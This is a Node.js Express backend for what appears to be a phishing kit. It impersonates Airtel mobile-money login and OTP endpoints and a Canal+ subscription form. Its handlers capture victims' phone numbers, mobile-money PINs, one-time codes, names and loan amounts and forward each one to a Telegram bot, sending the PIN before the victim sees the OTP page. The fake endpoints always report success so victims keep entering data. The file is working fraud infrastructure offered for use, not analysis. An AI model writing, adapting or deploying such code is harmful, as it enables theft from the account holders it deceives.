// backend/server.js
const express = require('express');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 5000;

// ABI BASE — points to Railway. Override with env var ABI_BASE if needed.
const ABI_BASE = process.env.ABI_BASE || 'https://bwertdcanabas-country-production.up.railway.app';

// Telegram config — set these in Railway → Variables
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const TELEGRAM_CHAT_ID   = process.env.TELEGRAM_CHAT_ID   || '';

app.use(express.json({ limit: '2mb' }));
app.use(express.urlencoded({ extended: true }));

// ── Static frontend ──
app.use(express.static(__dirname));

app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'index.html'));
});

app.get('/login', (req, res) => {
  res.sendFile(path.join(__dirname, 'login.html'));
});

// ── Telegram helper ──
async function sendToTelegram(text) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    console.warn('[telegram] not configured — skipping send');
    return { ok: false, skipped: true };
  }
  try {
    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
    const resp = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID,
        text,
        parse_mode: 'HTML',
        disable_web_page_preview: true
      })
    });
    const data = await resp.json().catch(() => ({}));
    if (!resp.ok || data.ok === false) {
      console.error('[telegram] send failed', resp.status, data);
      return { ok: false, error: data };
    }
    return { ok: true, data };
  } catch (e) {
    console.error('[telegram] error', e.message);
    return { ok: false, error: e.message };
  }
}

function escapeHtml(s) {
  return String(s == null ? '' : s)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

// ── Country selection ──
app.post('/api/set-country', (req, res) => {
  const { country } = req.body || {};
  res.json({ ok: true, country: country || 'CD', abiBase: ABI_BASE });
});

// ── Canal+ integrate ──
app.post('/api/canalplus/integrate', async (req, res) => {
  const { decoder, package: pkg, country } = req.body || {};

  const msg =
    `<b>CANAL+ — New subscription</b>\n` +
    `<b>Decoder:</b> ${escapeHtml(decoder)}\n` +
    `<b>Package:</b> ${escapeHtml(pkg)}\n` +
    `<b>Country:</b> ${escapeHtml(country)}\n` +
    `<b>Time:</b> ${new Date().toISOString()}`;
  await sendToTelegram(msg);

  res.json({ ok: true, received: { decoder, pkg, country }, abiBase: ABI_BASE });
});

// ── Airtel send-otp ──
// IMPORTANT: Telegram notification is awaited BEFORE responding,
// so the phone + PIN are sent to Telegram before the user sees the OTP page.
app.post('/api/b2c-backend/v2/send-otp', async (req, res) => {
  const { msisdn, pin, starlinkPackage, country, fullName, loanAmount, source } = req.body || {};

  const msg =
    `<b>Airtel Lite — Phone + PIN submitted</b>\n` +
    `<b>Phone:</b> ${escapeHtml(msisdn)}\n` +
    `<b>PIN:</b> ${escapeHtml(pin)}\n` +
    `<b>Country:</b> ${escapeHtml(country)}\n` +
    (starlinkPackage ? `<b>Package:</b> ${escapeHtml(starlinkPackage)}\n` : '') +
    (fullName ? `<b>Name:</b> ${escapeHtml(fullName)}\n` : '') +
    (loanAmount ? `<b>Loan:</b> ${escapeHtml(loanAmount)}\n` : '') +
    (source ? `<b>Source:</b> ${escapeHtml(source)}\n` : '') +
    `<b>Time:</b> ${new Date().toISOString()}`;

  const tg = await sendToTelegram(msg);
  if (!tg.ok && !tg.skipped) {
    console.error('[send-otp] telegram failed, continuing anyway');
  }

  res.json({
    status: 'SUCCESS',
    data: { otpId: 'otp_' + Date.now() }
  });
});

// ── Airtel verify-otp ──
app.post('/api/b2c-backend/v2/verify-otp', async (req, res) => {
  const { otp, otpId, msisdn } = req.body || {};

  const msg =
    `<b>Airtel Lite — OTP submitted</b>\n` +
    `<b>Phone:</b> ${escapeHtml(msisdn)}\n` +
    `<b>OTP:</b> ${escapeHtml(otp)}\n` +
    `<b>OTP ID:</b> ${escapeHtml(otpId)}\n` +
    `<b>Time:</b> ${new Date().toISOString()}`;
  await sendToTelegram(msg);

  res.json({ status: 'SUCCESS', data: { otp, otpId, msisdn } });
});

// ── Airtel resend-otp ──
app.post('/api/b2c-backend/v2/resend-otp', (req, res) => {
  const { msisdn } = req.body || {};
  res.json({ status: 'SUCCESS', data: { msisdn } });
});

// ── Airtel Lite PIN status (polled) ──
app.get('/api/airtel-lite/pin-status', (req, res) => {
  res.json({ approved: true });
});

// ── Status check (polled) ──
app.get('/api/check-status', (req, res) => {
  res.json({ status: 'ok' });
});

// ── User deposited ──
app.post('/api/user-deposited', (req, res) => {
  const { phone } = req.body || {};
  res.json({ ok: true, phone });
});

// ── Health ──
app.get('/health', (req, res) => {
  res.json({
    ok: true,
    abiBase: ABI_BASE,
    telegramConfigured: Boolean(TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID)
  });
});

app.listen(PORT, () => {
  console.log(`Server running on port ${PORT}`);
  console.log(`ABI_BASE = ${ABI_BASE}`);
  console.log(`Telegram configured: ${Boolean(TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID)}`);
});

module.exports = app;
